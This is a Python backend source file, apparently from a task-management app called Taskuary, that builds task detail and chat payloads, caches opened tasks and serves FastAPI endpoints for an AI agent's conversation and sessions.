            'origin': {**o,                                                                  # who's words are on it (origin.py)
                       # ...and the presses that trust them, in the same words as the held box's (senders.trust_offer)
                       # ...but none on his own task where only a notice kept from its agent made it a stranger's (origin.quiet): it holds nothing and
                       # names nobody to vouch for, so the offer fell back to his opener - trusted already, and their whole domain with them
                       **({'trust': _trust_offer(task_id, msgs), 'seen': senders.unvouched(d['task'], msgs)} if held or o['origin'] == 'stranger' and not origin.quiet(store, task_id) else {}),
                       # ...and whether the task is HELD for them (origin.hold): then the chat says so with its one Trust, and Came from says
                       # nothing more (the owner, 2026-11-11: Trust only on the task; the audit, 2026-11-15: two sentences, three Trust buttons)
                       **({'held': True} if held else {}),
                       # ...and what one of them tries to make an AI or the owner do, as triage or ranking read it (message.Danger) - and
                       # whom: 'owner' for a scam on them, 'agent' for text written to steer the AI (the owner, 2026-10-30)
                       'danger': dm.get('Danger'), 'danger_aim': (dm.get('DangerAim') or 'agent') if dm else None},
            # the same sender writing again and again about this one thing, said once (concierge.repeats) - counted here, no model
            'repeats': concierge.repeats(store, task_id, msgs, routes),
            # a WORKFLOW RUN has no message and no triage behind it: which workflow, and what started it (workflows.of_task)
            'workflow': workflows.of_task(store, d['task']),
            # which of the owner's workstreams it is under, for its small label and the picker (workstreams.py, the owner 2026-11-01)
            'workstream': hub_ws.label(store, hub_ws.of_task(store, task_id)),
            # an invite waiting on the owner, or a thread asking for a time: the row's Accept / Decline / Propose a new time / Find a time
            'calendar': _calendar_of(task_id, msgs),
            'messages': [x if x.get('stub') else _readable(x, verdicts.get(x['MessageId'])) for x in d['messages']],
            # ...and the earlier messages triage said its ask rests on, shown with them, never moved onto this task (rests_on, 2026-10-22)
            'earlier': _earlier({**d, 'messages': msgs, 'routes': routes}),
            # ...and a task Taskuary itself raised (an Advisor idea): who, and its one sentence - Came from's line, not a message card
            'raised': assistant.raised_by(store, d['task'], msgs),
            # ...and on a promise task, the owner's own mail the promise was made in, with whom it was made to: the page answers it as a
            # task's reply source, so Close out says "Answering <them>" and the row leads with Reply (store.promised_in, 2026-10-26)
            'owed': _owed(d),
            # ...and WHAT MADE IT, said once (conversation.started_by): the chat's first row and the box's chip name the same item
            'madeBy': conversation.started_by(store, d['task']),
            'artifacts': [_artifact_row(a) for a in d.get('artifacts') or []],
            # The detail page only needs lifecycle here; its terminal pane loads its own rich data.
            # Do not block selecting a task on git status.
            'session': session,
            # ...and THE SESSION ITS PAGE HOLDS, live or ended (hub_term.for_task `ended`): the page asked the list of every session beside
            # each task it opened, to find this one row (the walk of 2026-12-10)
            'term': session or hub_term.for_task(task_id, details=False, ended=True),
            # ...and a start UNDER WAY before it has a session (turnend.starting: a Continue, a carried-on turn), or one waiting
            # on a free agent slot: the Agent section says "Starting…" or "Waiting its turn" at once, not when the session first speaks (2026-11-04)
            'starting': turnend.starting(store, task_id),
            'queued': _queued_info(store.get_dispatch(task_id)),
            # ...and ITS STATUS, said once (taskstate.status_of): the header's pill draws it as the rail, the phone and the bell say it - and
            # whether anything runs for it now (State.working), the one fact the header's "agent working" reads
            'State': (S := _task_status(task_id, d)),
            # ...and what the task IS, the list's own State (taskstate): the table opens a task with no list row, and without it an
            # agent's own close read "stopped and saved" and opened on Close out (the owner, 2026-10-21)
            'state': (st := (S or {}).get('state')),
            # ...and what a watch on it waits for, in its one line (watch.line - the chip's hover and the rail's row say the same)
            'watch': watch.line(store, d['task']),
            # ...and its "back when ..." alone, for a page that already leads with the why (taskLayout.aboutOf)
            'watchBack': watch.back_when(d['task']) if watch.watching(d['task']) else '',
            # ...and WHERE IT IS UP TO, at rest (stages.json, the owner 2026-10-26): the page reads its own from what it draws, the same rules
            'stage': stages.of_task(store, d['task'], st, session, msgs),
            # ...and who closed it and why, one line, when its agent did (taskstate.closed_why)
            'closedWhy': taskstate.closed_why(store, d['task'], d.get('comments')),
            # ...and how its last run ENDED, in the run's own word (finished / failed / stopped / disconnected) - what taskstate read
            'runEnded': ran,
            # ...and the question it was still asking the owner when it ended (workerstate.left_asking): its Continue is the answer, and
            # says so (the owner, 2026-11-03: "it's asking me question but the ai closed the agent why?")
            # ...but a SIGN-IN it was waiting on is not answered in words (the owner, 2026-11-03: "agent is closed but it shows answer it??"):
            # its Continue opens the session and its browser again, and the agent asks for the sign-in there - `leftSignin` names the site
            'leftAsking': [r['text'] for r in left if r.get('ask') != 'signin'],
            'leftSignin': next((r['site'] for r in left if r.get('ask') == 'signin'), ''),
            'transcript': {'sid': tr['Sid'], 'agent': tr['Agent'], 'cwd': tr['Cwd'], 'brain': tr['Brain'],
                           'at': tr['CreatedAt'], 'chars': len(tr['Text'] or '')} if tr else None,
            # ...and WHICH BRAIN ACTUALLY RAN IT, for a session that has ended (_ran_on)
            'ranOn': _ran_on(task_id, tr),
            # ...and before any has, WHICH WILL (_will_run): the head's AI pill names it, never a bare "AI" (the owner, 2026-11-23)
            'willRun': _will_run(d['task']), 'nextAi': general.next_ai(store, task_id) or None,
            # ...and, where that AI stands in for one that is off, the line that says so (brainroute.stands_in): the pill's own words
            'aiOff': _safe_off(d['task']),
            # ...and why the router put its last AI call on that brain, for the AI pill's tooltip (brainroute.why_for_task)
            'routeWhy': _brainroute().why_for_task(store, task_id),
            # ...and how hard its work is, how sure its reader was, what data it carries - triage's word or the owner's (brainroute.judged)
            'judged': judged,
            # ...and what the agent step says when nothing is live: why it never started, or what it did before it went
            'agentStory': story,
            # ...and whether it works in a checkout: the header's Changes and the chat's landing card show then only, any kind (landing.has_checkout)
            # - and only where the card is his to see (landing.shown: Developer mode, or a checkout he named). The page drew them on its own
            # coding switch instead, so a general agent's Push card in his named checkout was raised, told to its agent, and never drawn
            # (design round 6, D1: "Press Push" three times on both CLIs, no card on screen)
            'checkout': _land.shown(store, task_id) and _land.has_checkout(store, task_id, (session or {}).get('cwd') or (tr or {}).get('Cwd') or ''),
            # ...and whether Fix it can run on its items: an outsider's only in GitHub's cloud, and only once the owner turned that
            # on - a button that could only say "turn it on" was offered anyway (the owner, 2026-10-12: "what does this do?")
            'batchOutside': batch_outside,
            # ...and what ended it upstream (a merge, a close): Close out says that instead of an empty reply nobody is owed
            'ended': _ended_line(task_id, d.get('comments')),
            # ...and Stop and save's write-up, running or just ended: Close out draws its stage until the draft replaces it (writeup.state)
            'writeup': _writeup_state(task_id),
            # ...and a BATCH's items, in ranked order, each with what the agent found and where it stands (batch.py)
            # (Warn: what ranking judged its text tries to make an agent do - a warning on the row, rank._order)
            'batch': [{k: i.get(k) for k in ('Place', 'Title', 'Link', 'State', 'Result', 'Overlap', 'EndedWhy', 'Propose', 'Fix', 'FixLink', 'Warn')}
                      | {'reviewed': bool(i.get('Sha')), 'canFix': True} for i in batch_rows] or None,
            'batchLine': _batch.progress(store, task_id, batch_rows),
            # ...and whether that ended session can be REOPENED rather than replaced. The id itself
            # stays here: the page needs to know a conversation is waiting, not how to address it.
            'resumable': {'sid': rs['Sid'], 'agent': rs['Agent'], 'cwd': rs['Cwd'], 'at': rs['CreatedAt']} if rs else None,
            # ...and a coding task running on an AI card is a chat, as a general task's is (general.on_card)
            'onCard': _gen_on_card(task_id)})


def _task_status(task_id: int, d: dict):
    """The task's one status (taskstate.statuses) for its page, from the detail already read - its latest review and run as the list row carries
    them. None where it could not be read (the page then reads its own)."""
    try:
        rv = (d.get('reviews') or [{}])[0]
        rn = max(d.get('runs') or [{}], key=lambda r: r.get('RunId') or 0)
        return taskstate.statuses(store, [{**d['task'], 'ReviewStatus': rv.get('Status'), 'RunStatus': rn.get('Status')}]).get(task_id)
    except Exception as e:
        logger.debug(f'task {task_id}: status skipped - {e}'); return None


def _writeup_state(task_id: int):
    from . import writeup
    return writeup.state(task_id)


def _ended_line(task_id: int, comments=None):
    from .channels import ended_line
    try: return ended_line(store, task_id, comments)
    except Exception as e:
        logger.debug(f'task {task_id}: ended line skipped - {e}'); return None


def _trust_offer(task_id: int, msgs=None):
    "senders.trust_offer, never in the way of opening the task: an offer that could not be worded is the plain Trust them."
    from . import senders
    try: return senders.trust_offer(store, task_id, msgs)
    except Exception as e:
        logger.debug(f'task {task_id}: trust offer skipped - {e}'); return {'person': 'Trust them', 'org': None}

def _agent_story(task_id: int):
    """funnel.agent_story, never in the way of opening the task: a broken story is a missing line, not a 500."""
    from . import funnel
    try: return funnel.agent_story(store, task_id)
    except Exception as e:
        logger.debug(f'task {task_id}: agent story skipped - {e}'); return None


def _brainroute():
    from . import brainroute
    return brainroute


def _will_run(task) -> dict | None:
    """The AI this task's agent would start on now - the router's own answer for its job (brainroute.runs), the one Settings' cards say -
    as {pick, brain, model}; None where nothing would run."""
    from .agents import CODING_KINDS
    try: x = _brainroute().runs(store, 'coding' if str((task or {}).get('Kind') or '').lower() in CODING_KINDS else 'general')
    except Exception as e: logger.debug(f'will_run: {e}'); return None
    return {'pick': x['pick'], 'brain': x['brain'], 'model': x['model']} if x.get('pick') else None


def _safe_off(task) -> str:
    "brainroute.stands_in, never failing the task's read."
    from .agents import CODING_KINDS
    if str((task or {}).get('Kind') or '').lower() in CODING_KINDS: return ''
    try: return _brainroute().stands_in(store, task)
    except Exception as e: logger.debug(f'ai off: {e}'); return ''


def _ran_on(task_id: int, tr=None):
    """Which brain actually ran this task's last session, once that session is gone.

    A LIVE session says so itself - general.info reports the connector it reached for, a pty says
    its CLI - and the card reads that first. A CLOSED one said nothing, so the card fell back to the
    CODING ROSTER, which names the brain a role WOULD run on today: a researcher session that ran on
    the owner's Azure OpenAI connector came back an hour later labelled "brain claude", the default
    for a role with no override (the owner, 2026-09-22: "claude did not open but azure openai did").

    Both records exist. A general session saves its pick and model to resume from (store.save_session:
    'connector:7', 'gpt-5.4'), and a pty session's transcript carries the brain it ran. The newer of
    the two is what ran last, and a connector is named as the owner named it, not by its type."""
    saved = store.saved_session(task_id) or {}
    pick, kept = _brainroute().ran_pick(store, task_id, tr or {}, saved)
    if kept:
        if pick.startswith('connector:'):
            c = store.get_connector(int(pick.split(':', 1)[1])) or {}
            name = c.get('Name') or c.get('Type') or 'AI connector'
        else: name = pick.split(':', 1)[-1] or pick
        from .aidefaults import runs                 # ...the model as that brain runs it: a Claude name saved on Codex is Codex's own
        from .aiusage import ran_model               # ...and the one that answered, by its run's own record, before what was saved
        from .harness import road
        from .general import picked_on               # ...his pick before the turn that runs it
        return {'brain': name, 'model': picked_on(store, task_id, pick) or ran_model(store, task_id, (pick, road(store, pick, install=False))) or runs(store, pick, saved.get('Model')), 'pick': pick}
    # ...with the pick it is in the AI pickers (`pick`), so the task's head marks the one at work (TaskPage's SwitchAi)
    return {'brain': tr['Brain'], 'model': '', 'pick': pick} if pick else None


def _resumable(task_id: int):
    """(the session this task can be continued from, why it cannot). One judgement for the button
    and the door behind it, so the page never offers what the endpoint will refuse."""
    row = store.resumable_session(task_id)
    if not row: return None, 'no saved session to continue - that agent never named a conversation we can reopen'
    if not store.get_agent(row['Agent'] or ''):
        return None, f'the agent "{row["Agent"]}" it ran as is no longer configured; use Run another agent'
    if not (row['Cwd'] and Path(row['Cwd']).is_dir()):
        return None, f'the checkout it worked in no longer exists: {row["Cwd"]}'
    return row, ''

def _workerstate():
    from . import workerstate
    return workerstate



def _assistant_payload(task_id: int, session=None):
    from . import browserview, general
    task = store.get_task(task_id)
    if not task: raise HTTPException(404, 'task not found')
    # ...READ on every task, a coding one too (the owner, 2026-11-25: "it should be exactly the same"): its files and its action cards stand in
    # its chat as a chat task's do
    session = session or general.session_for(task_id)
    kept = general.waiting_lines(store, task_id, shown=True)          # ...BEFORE the conversation: a turn takes a line from one into the other
    messages = general.with_failure(store, task_id, general.shown_history(store, task_id))
    took = {(m.get('line'), m.get('createdAt'), ''.join(c.get('text', '') for c in m.get('content') or [])) for m in messages if m['role'] == 'user'}
    kept = [w for w in kept if (w.get('line'), w['at'], w['text']) not in took]
    answers = [(str(m.get('createdAt') or ''), m['id']) for m in messages if m['role'] == 'assistant']
    from . import outputs
    # ...but a card made BEFORE the owner's line that began that answer's turn is no card of it: a reply drafted on arrival was named with the
    # answer to his "make it shorter", so its card - and once replaced, its record - stood under his line (the owner, 2026-11-10: "it reqrote in
    # place then put it under the prompt"). It stands under the row it came after: the mail it answers, an earlier answer
    rows = [(str(m.get('createdAt') or ''), m['id']) for m in messages]
    asked = [str(m.get('createdAt') or '') for m in messages if m['role'] == 'user' and not m.get('brief') and not m.get('press')]
    def at_turn(at):
        at = str(at or ''); a = next(((s, mid) for s, mid in answers if s >= at), None)
        if a and any(at < u <= a[0] for u in asked): return next((mid for s, mid in reversed(rows) if s <= at), None)
        return a and a[1]
    # AN ACT IS DRAWN IN THE TURN THAT SET IT UP (the owner, 2026-11-05): every proposal on a tool a catalogue card declares an action view
    # for (a post, a tracker comment - connectorcatalog.action_for), waiting or answered, with the answer it belongs to and who it goes out
    # as - ActionCard draws what the card declares, and once it went, that it did and where
    # ...and what it IS (card.view: done, failed, set aside and why - his no is "dismissed", what Taskuary set aside is not): one settled as its
    # chat keeps it, never read off its review again (card.posts)
    from . import card
    cards = [{**c, 'after': at_turn(c.get('CreatedAt'))} for c in card.posts(store, task_id)]
    # ...ITS FILES OFF ONE WALK OF ITS FOLDER AND ONE READ OF ITS TURNS (readonce: a poll walked it twice and read its turns three times)
    from .readonce import once
    with once(), slowwhere.part('files'):
        on_cards = outputs.on_cards(store, task_id)
        shown = outputs.shown_paths(store, task_id) if outputs.listing(task_id) else ()          # ...the files drawn in the chat, the only ones opened
        made = [{**o, 'by': by.get(o['path'])} for by in [outputs.made_by(store, task_id)] for o in outputs.made(store, task_id, shown) if o.get('name') not in on_cards]
        versions = [o for o in outputs.turn_versions(store, task_id, shown) if o.get('name') not in on_cards]
    # ...every other card stands where the chat's log put it (chatlog.advance): the payload names no turn for one
    return {'messages': messages,
            'cards': cards,
            # THE OWNER'S LINES NO TURN HAS TAKEN YET (general.wait_line, the owner 2026-11-07): kept as they were sent, drawn on every screen as
            # waiting for the agent, each at the time it was typed
            # ...and whether a turn works is the chat's one answer (/conversation `working`, `started`; the task's State), never said again here
            'waiting': kept,
            'demo': demo.enabled(),          # the demo's turns are written in advance: no AI to connect, so no banner asking for one
            # the files the agent made for this task (outputs.py): listed on the canvas, and a chip where an answer names one
            # ...by the turn that wrote it (outputs.made_by: its stored row) - one no turn wrote is under none, never guessed from its clock
            # ...never a file a card carries: it is drawn on that card (outputs.on_cards); nor one he attached, until a turn writes it (outputs.made)
            # ...AND A FILE IS DRAWN IN THE CHAT ONLY WHERE `show` HANDED IT OVER, at that step (the owner's live task, 2026-11-25: "it should work
            # through what it needs and action cards, not a bunch of artifacts"); this list is the task's files
            'outputs': made,
            # ...and each EARLIER turn's own version of a file a later turn changed (outputs.turn_versions): drawn under that turn instead
            'turnOutputs': versions,
            # ONE ENTRY PER CLI, and only the installed ones: this listed a provider per worker
            # profile, so five profiles on Claude read as five brains (the owner, 2026-09-18).
            'providers': general.brain_options(store, keep=(pick := general.default_pick(store, task))),
            # what the chat WOULD run on if nobody picks: the picker showed providers[0] instead,
            # which is always a CLI, so a task with no session nominated a coding agent (TQ-0420)
            # ...read once: the reading judges who the task's people are (brainroute.facts), a few database reads a time
            'defaultPick': pick,
            # a walk whose session is still being opened is WORK IN FLIGHT, not an idle conversation
            'starting': turnend.starting(store, task_id),
            # THE RAISED HAND, where the owner is standing. The agent's question and the answers it
            # offered have been recorded since PW-225 and nothing ever showed them: the workspace got
            # the prose ("tell me when you're signed in") and the two choices it named were never
            # clickable anywhere (2026-09-15). The chip said "needs you"; the question did not.
            # ...from WHICHEVER run is live on the task: an agent asking from a terminal on a general task drew "Agent asked you
            # something" over an empty canvas, its question only in the rail row's hover (the UI audit's W6, 2026-10-21)
            # ...and a chat agent's question after its process idled out or the server restarted (taskstate.open_question, the owner 2026-11-07):
            # still open, and `resting` - typing answers it as the next turn, which starts the agent again
            # ...and a step handed over on a page that has closed since says so, its one press bringing it back (browsergate.shown_ask)
            'asking': (asking_ := taskstate.asking(store, task, session)),
            # A HELD BROWSER ACT IS APPROVED IN THE CONVERSATION (2026-10-25): its card sat inside the hidden Close out, so the owner reached it only
            # by Stop and save - which closed the agent's browser, and then Approve said "the agent's browser is closed"
            'browserActs': (acts_ := taskstate.browser_acts(store, task_id)),
            # ...and THE ONE FACT OF ITS BROWSER, said once here (browserview.pane) - the page drew its own answer from the ask's id
            'needsOwner': (pg_ := browserview.pane(store, task_id, getattr(session, 'sid', '') if session else '', asking_, acts_))['waits'],
            'page': pg_ if pg_['sid'] else None,
            # triage's reading of the thread (who asks what, the owner's part, the mails aside): None before the first verdict
            'thread': store.task_thread(task_id),
            'session': session.info(tail=3) if session else None}

def _revisioned(got, rev: str = ''):
    """ONE ANSWER TO "UNCHANGED" FOR EVERY POLLED READ (the conversation's `rev`, now the task's own read and the chat's state): `rev` is the
    name of what the page holds - when it is still the answer, only that name comes back (`same`), not 5-9 KB the page already draws. A live
    session's idle clock and screen lines are outside the name: they move on every read of a working agent, and the page draws them over its
    own socket (the page's calming poll leaves them out the same way). So is a status's write mark (taskstate.statuses `rev`)."""
    if not isinstance(got, dict): return got
    def calm(v):
        if isinstance(v, dict):
            return {k: calm(x) for k, x in v.items() if not ('sid' in v and k in ('idle', 'tail') or k == 'rev' and 'on_you' in v)}
        return [calm(x) for x in v] if isinstance(v, list) else v
    import hashlib
    name = got.get('rev') or hashlib.sha1(json.dumps(calm(got), default=str, sort_keys=True).encode()).hexdigest()[:16]
    return {'rev': name, 'same': True} if rev and rev == name else {**got, 'rev': name}

@app.get('/api/tasks/{task_id}/assistant')
def assistant_state(task_id: int, rev: str = ''):
    out = _assistant_payload(task_id)
    if demo.enabled(): demo.scene_opened(store, task_id)          # ...the one scripted scene, where it was asked for: it starts once its chat is open
    return _revisioned(out, rev)

@app.get('/api/tasks/{task_id}/conversation')
def conversation_list(task_id: int, rev: str = '', level: str = ''):
    """THE TASK'S CHAT, ONE LOG FOR EVERY KIND OF AGENT, IN ONE ANSWER (_chat_read). `rev`: what the page already holds - unchanged, only its
    name comes back. `level`: how much of the work it shows, the chat's own choice (summary, steps, everything) - else its kind's setting."""
    if demo.enabled(): demo.scene_opened(store, task_id)          # ...the one scripted scene, where it was asked for: it starts once its chat is open
    return _chat_read(task_id, level, rev)

CHAT_KEPT = 15.          # seconds a chat's name answers its poll on the stamp alone (_chat_read)

def _chat_read(task_id: int, level: str = '', rev: str = '', newest: bool = False) -> dict:
    """WHAT THE TASK'S CHAT IS DRAWN FROM, ONE READ OF ONE ROUTE (the owner, 2026-12-09: "we made this one chat, append only, how can it not
    be?"): its transcript as the log keeps it (chatlog.serve) and everything the chat stands on beside it - the agent's state, its pick, the
    card it holds, its session (`chat`, _assistant_payload) - under one name, `rev`: the log's (chatlog.stamp) and the state's. A poll naming
    it while both still stand gets that name alone; changed, only what moved from the list it held (funnel_presentation.since).
    THE POLL THAT MOVED NOTHING IS THE STAMP'S ONE STATEMENT (design-gaps 3: it built the whole state, 28 statements, to compare a name):
    the name this read answered is kept by the stamp it was read under (`_chat_names`), and a poll naming it while that stamp stands is
    `same` with nothing else read. What no table and no session holds (a file on disk, an installed CLI) is read again after CHAT_KEPT s.
    `newest`: a long chat's newest part (chatlog._part), as its open answers it - under a name of its own, so the page's next poll, naming it, is
    answered with what that part left out: the older turns' steps, by the one road that says what moved (since)."""
    from . import chatlog, funnel_presentation
    from .readonce import once
    if (name := chatlog.stamp(store, task_id, level)) is None: raise HTTPException(404, 'task not found')
    names = store.__dict__.setdefault('_chat_names', {})
    if rev and (kept := names.get((task_id, level))) and kept[:2] == (name, rev) and time.monotonic() - kept[2] < CHAT_KEPT: return {'rev': rev, 'same': True}
    with once():
        # ...a poll's name checked first; a first read waits for the pass the writes before it queued (chatlog.serve), then reads the state
        state = lambda: _stood('chat', task_id, lambda: _revisioned(_assistant_payload(task_id)))
        chat = rev and state()
        if chat and rev == f"{name}~{chat['rev']}": return {'rev': rev, 'same': True}
        with slowwhere.part('transcript'): got = chatlog.serve(store, task_id, level or None, rev.split('~')[0], newest)
        chat = chat or state()
        if got['rev'] == name and not got.get('unread'): names[(task_id, level)] = (name, f"{name}~{chat['rev']}", time.monotonic())
        got = {**got, 'chat': chat, 'rev': f"{got['rev']}~{chat['rev']}{'~newest' if got.get('unread') else ''}"}
    return funnel_presentation.since(store, got, rev or None, ('chat', task_id), 'rev', lambda o: o.get('id') if isinstance(o, dict) else None, ())

@app.get('/api/tasks/{task_id}/open')
def task_open_answer(task_id: int, ahead: bool = False, look: bool = False):
    """The open as the page asks it (task_open), in the bytes its read model keeps (_open_kept): never encoded again, nor on the event loop.
    `look`: the page's read behind a move that answered from a read gone old (_walk_answer `look`) - read again for what no write names."""
    out, body = _open_kept(task_id, look=look)
    if not ahead: assistant_seen(task_id)
    return Response(body, media_type='application/json') if body is not None else _encoded(out)

def task_open(task_id: int, ahead: bool = False):
    """OPENING A TASK IS ONE READ (the owner, 2026-12-03: "opening a task is just loading a transcript. There should not be anything else"): its
    header facts (task_detail), its transcript as the log keeps it with the one card that waits (chatlog.serve) and its agent's state, in one
    answer on one pass of the store - three reads asked side by side queued on its lock, 110-180 ms each on a 300-row task. It is also the
    touch that keeps the agent's CLI open while the task is on screen (assistant_seen): the page posts that only once a minute after.
    It READS what was written, writes nothing and queues nothing (the owner, 2026-12-09: "if anything changes it comes in on the agent canvas.
    no need to reload or check the task"): the log's catch-up (chatlog.catch_up - the turn's CLI log, mail that came in at rest, the cards) and
    what a task's words make it (origin.judge) are the pass every write queues (advance_soon); what it writes reaches the page as every write
    does (task-changed)."""
    out, body = _open_kept(task_id)
    if out is None: out = json.loads(body)
    if ahead: return out        # ...a row nobody has opened - the rail's own read, the pointer over it (taskDetail): the same answer, and no touch
    assistant_seen(task_id)
    return out

def _open_read(task_id: int) -> dict:
    "The open's one read, and nothing it touches: what its read model keeps (_open_kept)."
    from .readonce import once
    with store.held_settings(), once():
        return {'task': _task_detail(task_id), 'conversation': _chat_read(task_id, newest=True)}

# THE OPEN'S READ MODEL: A TASK AT REST IS READ ONCE, AND ANSWERED FROM THAT READ UNTIL A WRITE MOVES IT (the owner, 2026-12-14: "Instant is
# the goal for every freaking button. Get this right once and for all"). A task's open was built from nothing at every ask - its mail, its
# transcript, every card's view, every file of every turn: 0.15-0.5 s for a task of a hundred turns, 1.6 MB encoded each time - by the rail's
# read ahead, by the pointer over its row, by the press, and again inside the answer of every Next and Back that landed on it. Nothing had
# been written to it between any two of them.
# What an open answers has a NAME (_open_name), kept exact by the writes themselves: its chat's stamp (chatlog.stamp - the Rev every write to
# the task's own rows moves by trigger, in any process: store.CHAT_INPUTS; who is trusted and every setting a card reads: change_gen 'trust')
# and the connection cards' count (change_gen 'connector': what a card's Send reads). While the name stands the read stands, and is answered
# in the bytes it was encoded to. A task with anything live on it - a session, a start in flight or queued, a write-up, a routine at work -
# has no name: it is read afresh every time, as before. A page that holds the read by that name is told so in one word (_walk_answer `have`)
# and nothing is sent.
# What no write names (a file in its folder, a CLI installed, an AI card looked at) is read again once the read is OPEN_LOOK s old - never
# inside a press: the move answers from the read it has and says it is old (`look`), and the page asks for the look behind it, as a read of
# its own. Where that read no longer says the same, the kept one is dropped under a name never given again.
OPENS_BYTES, OPEN_LOOK = 64 << 20, 15.
_OPENS_LOCK = threading.Lock()
def _opens() -> tuple:
    "This store's kept opens and their names' salts: ({task id: (name, when read, its chat's `n`, bytes)}, {task id: looks that found it changed})."
    return store.__dict__.setdefault('_opens', (collections.OrderedDict(), {}))

def _open_name(task_id: int, steps: bool = True) -> str | None:
    """THE ONE NAME A TASK'S KEPT READS ARE KEPT BY - '' while anything of it is in flight (nothing is kept), None for no such task. `steps`:
    what its open answers (its whole chat, chatlog.stamp), kept only at rest. Not `steps`: what its chat stands on beside its rows - the task's
    read, its agent's state (_stood) - by its log but for the steps of the turn at work (chatlog.stood), so a streamed step moves none of it.
    Every table either reads of a task moves its name (store.CHAT_INPUTS; beside the chat, store.BESIDE_INPUTS)."""
    from . import chatlog, writeup
    if (n := (chatlog.stamp if steps else chatlog.stood)(store, task_id)) is None: return None
    # ...in flight: a start behind its turn, a write-up running, a start that waits its turn - a read kept across one said "agent done" while it
    # worked (Fable, 2026-12-15: locked rule 6). An open, also its session's moment or a routine at work (chatlog._moment)
    if (steps and not n.endswith('.')) or turnend.starting(store, task_id) or writeup.running(task_id): return ''
    # ...but a start that FAILED for good waits on nothing but his Retry: its queue row, as it stands, is part of the name
    r = store._one("SELECT (SELECT Gen FROM change_gen WHERE Tbl='connector') AS g, (SELECT QId || '.' || IFNULL(State, '') || '.' || IFNULL(Attempts, 0) || '.' "
                   "|| IFNULL(NextAt, '') || '.' || IFNULL(BehindTaskId, '') FROM dispatchq WHERE TaskId=?) AS q", (int(task_id),)) or {}
    if (q := r.get('q')) and (q.split('.')[1] != 'failed' or q.split('.')[3:] != ['', '']): return ''
    # ...and a session of it that ended and is still listed (hub_term.for_task `ended`: what Done and Pause need) is no row of any table -
    # nor is a live terminal's phase (working, parked on a prompt): what stands beside the chat of a task with one is read afresh (Fable, 2026-12-15)
    ts = [(k, x) for k, x in list(hub_term.SESSIONS.items()) if x.task_id == task_id]
    if not steps and any(getattr(x, 'alive', False) for _, x in ts): return ''
    return f"{n}{r.get('g') or 0}.{_opens()[1].get(task_id, 0)}.{q or ''}.{','.join(str(k) for k, _ in ts)}"

def _open_old(task_id: int) -> bool:
    "Is the read kept of task `task_id` old enough to be looked at again for what no write names."
    return bool((k := _opens()[0].get(task_id)) and time.monotonic() - k[1] > OPEN_LOOK)

def _open_kept(task_id: int, name=None, look: bool = False) -> tuple:
    """Task `task_id`'s open: (the read, None) where it was read now and is not kept, (None, its bytes) from its read model - what it holds
    under the task's name as it stands (`name`: already asked), else read now and kept where the name stood through the whole read.
    `look`: a kept read gone old is read again, and dropped where it no longer says the same."""
    name, (kept, salt) = _open_name(task_id) if name is None else name, _opens()
    k = kept.get(task_id) if name else None
    if k and k[0] != name: k = None
    slowwhere.note('open', 'live' if not name else 'fresh' if not k else 'look' if look and _open_old(task_id) else 'kept')
    if k and not (look and _open_old(task_id)): return None, k[3]
    # ...read apart from what this answer has read so far, and named again after it the same way (store.request_reads keeps a read for a
    # second, whatever another process wrote meanwhile): what is kept was read wholly between two looks at a name that did not move
    with _read_afresh(), slowwhere.part('opening'): out = _open_read(task_id)
    with _read_afresh(): stood = bool(name) and name == _open_name(task_id)
    # ...and only a chat whose answer is whole (never a part said against a list the page held)
    if not stood or not isinstance(n := (out.get('conversation') or {}).get('n'), list):
        if k: kept.pop(task_id, None)
        return out, None
    with _OPENS_LOCK:
        if k:
            # ...the look: the same but for its chat's place in the order of answers (chatlog.nth) - the read stands, from now
            if _encoded({**out, 'conversation': {**out['conversation'], 'n': k[2]}, 'name': name}).body == k[3]:
                kept[task_id] = (name, time.monotonic(), k[2], k[3]); return None, k[3]
            kept.pop(task_id, None); salt[task_id] = salt.get(task_id, 0) + 1
            return out, None
        k = (name, time.monotonic(), n, _encoded({**out, 'name': name}).body)
        kept.pop(task_id, None); kept[task_id] = k
        while len(kept) > 1 and sum(len(x[3]) for x in kept.values()) > OPENS_BYTES: kept.popitem(last=False)
    return None, k[3]

@contextlib.contextmanager
def _read_afresh():
    "Inside, this answer's plain reads are asked of the database again, and kept among themselves only (store.request_reads)."
    tok = store_mod._REQ.set({}) if store_mod._REQ.get() is not None else None
    try: yield
    finally:
        if tok is not None: store_mod._REQ.reset(tok)

@app.get('/api/tasks/{task_id}/turns/{n}/outputs')
def turn_outputs(task_id: int, n: int):
    """The outputs a finished turn's shut rows left out of its chat (chatlog._cut), fetched when he opens one: {steps: {step id: output}} - and
    its edits' diffs (chatlog._edit_cut): {edits: {step id: edit}}."""
    from . import chatlog
    return {'steps': chatlog.turn_outputs(store, task_id, n), 'edits': chatlog.turn_edits(store, task_id, n)}


@app.post('/api/tasks/{task_id}/assistant/session')
def assistant_session(task_id: int, body: AssistantSessionBody = None):
    from . import general
    body = body or AssistantSessionBody()
    # Opening a FINISHED chat must not resurrect it. GeneralWorkspace posts here on mount, so
    # merely LOOKING at a closed conversation started a live session; it parked with nothing to
    # answer, and BoardView.laneOf - which reads a session that began after ClosedAt as "somebody
    # picked this back up" - filed a done task under Waiting on you, where TQ-0291 sat for
    # forty-five minutes. Reading a closed conversation is reading, not resuming. Sending a
    # message still starts one, because that IS picking it back up.
    t = store.get_task(task_id) or {}
    if t.get('Status') in ('done', 'dropped') and not general.session_for(task_id):
        return _assistant_payload(task_id)
    # The dock and WhatsApp are two views of one assistant. Choosing its provider here is a
    # configuration change, not a tab-local preference that vanishes on restart.
    if general.is_dock(t) and body.pick:
        store.set_setting('assistant_ai', str(body.pick), ACTOR)
        from . import aidefaults
        aidefaults.keep_model(store, 'assistant_model', body.model, ACTOR, str(body.pick))
    try: session = general.start_session(store, task_id, body.connector_id, body.model, ACTOR, body.pick)
    except (ValueError, RuntimeError) as e: return _chat_failed(e)
    return _assistant_payload(task_id, session)


def _chat_failed(e):
    "A chat that could not start or answer, said once with its fix (failures.classify): a signed-out CLI read as an app bug (2026-10-25)."
    from . import failures
    c = failures.classify(e, act='assistant.message')
    return JSONResponse(status_code=422, content={'detail': c['sentence'], 'fix': c['fix'], 'retry': c['retry']})

def _demo_turn(task_id: int, text: str, line_id=None):
    """THE DEMO HAS NO AI (the owner, 2026-11-05: "of course no prompts work since there is no AI"): what is typed into a task's chat is
    kept, and the answer under it says so in plain words - never "No AI is connected" over a chat whose turns were all written in
    advance. None off the demo, and for the Assistant's own chat, which the demo answers from its recordings."""
    from . import general
    if not demo.enabled() or general.is_dock(store.get_task(task_id)) or not str(text or '').strip(): return None
